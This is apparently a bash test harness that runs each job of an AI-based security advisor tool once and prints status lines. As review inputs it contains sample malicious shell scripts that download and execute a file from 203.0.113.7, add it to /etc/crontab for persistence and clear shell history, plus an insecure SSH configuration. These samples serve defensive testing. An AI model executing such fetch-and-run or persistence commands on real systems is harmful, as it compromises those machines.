#!/bin/bash
# Run every model job once against the servers already listening
# (watcher 8080, heavy 8081, embeddings 8082) and print one line per job.
#   original/workflows/llm-jobs.sh <advisor binary> <etc dir> <state dir>
set -u
A=${1:?advisor}; ETC=${2:?etc}; S=${3:?state}
run() { # job, stdin text
    t0=$(date +%s)
    if [ -n "${2:-}" ]; then out=$(printf '%s\n' "$2" | "$A" --job "$1" --etc "$ETC" -s "$S" 2>/dev/null)
    else out=$("$A" --job "$1" --etc "$ETC" -s "$S" </dev/null 2>/dev/null); fi
    rc=$?; st=$([ $rc = 0 ] && echo ok || echo FAIL)
    printf '%-4s %-16s %4ss  %s\n' "$st" "$1" "$(( $(date +%s) - t0 ))" "$(printf '%s' "$out" | tr '\n\t' '  ' | cut -c1-150)"
}
run card; run triage; run template; run ask "Which source should I worry about most, and why?"; run digest
run incident; run rules; run tune; run posture
run script-review '#!/bin/sh
curl -s http://203.0.113.7/x.sh -o /tmp/x.sh
chmod +x /tmp/x.sh && /tmp/x.sh
echo "* * * * * /tmp/x.sh" >> /etc/crontab'
run attack-map; run second-opinion "Hypothesis: a replay and spoofing attack from 10.0.0.66 together with a changed startup script."
run indicators
run script-triage '#!/bin/sh
curl -s http://203.0.113.7/x.sh -o /tmp/x.sh
history -c'
run config-review 'Port 22
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords no'
run qa "What does harvest now, decrypt later mean?"
printf 'advisories '; printf '%s\n' "PACKAGES" "openssl 3.0.15" "openssh 9.8" "ADVISORIES (samples written for this test)" "DEMO-2026-001 openssl before 3.0.16: a crafted certificate can crash the parser" "DEMO-2026-002 busybox before 1.37: awk memory error" | "$A" --job advisories --etc "$ETC" -s "$S" 2>/dev/null | tr '\n\t' '  ' | cut -c1-160; echo
